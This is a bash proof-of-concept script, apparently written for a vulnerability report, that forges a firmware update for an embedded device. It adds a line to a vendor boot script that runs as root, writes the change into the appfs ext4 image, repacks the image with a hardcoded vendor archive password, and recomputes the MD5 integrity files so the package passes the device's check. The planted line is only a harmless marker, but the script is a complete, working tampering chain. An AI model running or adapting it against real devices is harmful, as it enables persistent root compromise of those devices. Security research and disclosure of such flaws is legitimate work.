#!/usr/bin/env bash
# B07-23 PoC step 2: forge the appfs partition (mounted as /mnt/app) and build the update package.
# usage: forge_appfs.sh <_work dir>
set -euo pipefail
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
W="$1"
PY="$HOME/.conda/envs/iotverify/bin/python"
cd "$W"
rm -rf poc && mkdir -p poc/pkg poc/img
cp -al fw/pkg/update poc/pkg/update
K=poc/pkg/update/ISP/Kernel
rm -f $K/appfs.dat $K/appfs.md5 $K/appfs.full.md5

# 1) attacker edit of the vendor boot script /mnt/app/aver/go.sh (run as root by /etc/init.d/S48ladon.sh)
"$PY" -I - "$W/app/go.sh" "$W/poc/go.sh" <<'PYEOF'
import sys
src, dst = sys.argv[1], sys.argv[2]
lines = open(src, encoding="utf-8", errors="surrogateescape").read().split("\n")
k = max(i for i, l in enumerate(lines) if l.strip() == "exit 0")   # last 'exit 0'
ins = ['', '# POC-BACKDOOR (B07-23): one attacker line added to the vendor boot script; runs as root at every boot',
       'echo "POC-BACKDOOR ran as uid=$(id -u) on $(uname -n)" > /mnt/var/poc_backdoor.log']
lines[k:k] = ins
open(dst, "w", encoding="utf-8", errors="surrogateescape").write("\n".join(lines))
print("go.sh: %d lines -> %d lines, backdoor inserted before line %d" % (len(lines) - len(ins), len(lines), k + 1))
PYEOF
diff app/go.sh poc/go.sh | sed 's/^/    /' || true

# 2) put it into a copy of the decrypted appfs ext4 image (debugfs, read-only on the vendor files)
cp appfs.raw poc/img/appfs_mod.raw
debugfs -w -R "rm /aver/go.sh" poc/img/appfs_mod.raw >/dev/null 2>&1
debugfs -w -R "write $W/poc/go.sh /aver/go.sh" poc/img/appfs_mod.raw >/dev/null 2>&1
debugfs -w -R "sif /aver/go.sh mode 0100755" poc/img/appfs_mod.raw >/dev/null 2>&1
debugfs -w -R "sif /aver/go.sh uid 0" poc/img/appfs_mod.raw >/dev/null 2>&1
debugfs -w -R "sif /aver/go.sh gid 0" poc/img/appfs_mod.raw >/dev/null 2>&1
echo "--- modified appfs image: inode of /aver/go.sh"
debugfs -R "stat /aver/go.sh" poc/img/appfs_mod.raw 2>/dev/null | command grep -E "^Inode:|Mode:|User:|Group:|Size:" | sed 's/^/    /'
echo "--- fsck of the modified image"; e2fsck -fn poc/img/appfs_mod.raw 2>&1 | tail -2 | sed 's/^/    /'
echo "--- marker in vendor image: $(grep -a -c 'POC-BACKDOOR' appfs.raw || true) occurrence(s); in forged image: $(grep -a -c 'POC-BACKDOOR' poc/img/appfs_mod.raw || true) occurrence(s)"

# 3) re-encode exactly in the vendor container format
"$PY" -I tools/raw2sparse.py poc/img/appfs_mod.raw poc/img/appfs.ext4.emmc.bin.raw | sed 's/^/    /'
# 7z container with the vendor password, same method line as the vendor files ("AES-256 Deflate");
# p7zip 16.02 uses AES-256 by default for -p
( cd poc/img && rm -f t.7z t2.7z t3.7z t4.7z ../appfs.dat && 7za a -t7z -pAVer3669 -m0=Deflate -mx=5 ../appfs.dat appfs.ext4.emmc.bin.raw >/dev/null )
mv poc/appfs.dat $K/appfs.dat
# vendor *.md5 files are 32 hex chars without a newline (compare_integrity uses strcmp on the raw bytes)
printf '%s' "$(md5sum < poc/img/appfs.ext4.emmc.bin.raw | cut -c1-32)" > $K/appfs.md5
printf '%s' "$(md5sum < poc/img/appfs_mod.raw | cut -c1-32)" > $K/appfs.full.md5
echo "appfs.md5      (forged, attacker-recomputed): $(cat $K/appfs.md5)"
echo "appfs.full.md5 (forged, attacker-recomputed): $(cat $K/appfs.full.md5)"
echo "vendor values  appfs.md5=92f1721f157f6501206cb21b9932c47e appfs.full.md5=2334769bc1a9a8caa243cff78d4db164"
echo "--- forged container: 7z l -slt"
7z l -slt $K/appfs.dat | command grep -E "^(Path|Size|Method|Encrypted) " | sed 's/^/    /'
echo "--- 7z t -pAVer3669 of the forged container"
7z t -pAVer3669 $K/appfs.dat | tail -8 | sed 's/^/    /'

# 4) the update tar the web CGI / ladon hands to thanos (same layout as the vendor 0.0.0000.78.dat)
( cd poc/pkg && tar --format=ustar --numeric-owner -cf "$W/poc/isp_forged.tar" update )
ls -l poc/isp_forged.tar | awk '{print "isp_forged.tar bytes:", $5}'
( cd poc && sha256sum isp_forged.tar img/appfs_mod.raw pkg/update/ISP/Kernel/appfs.dat pkg/update/ISP/Bin/thanos > poc.sha256 )
cat poc/poc.sha256
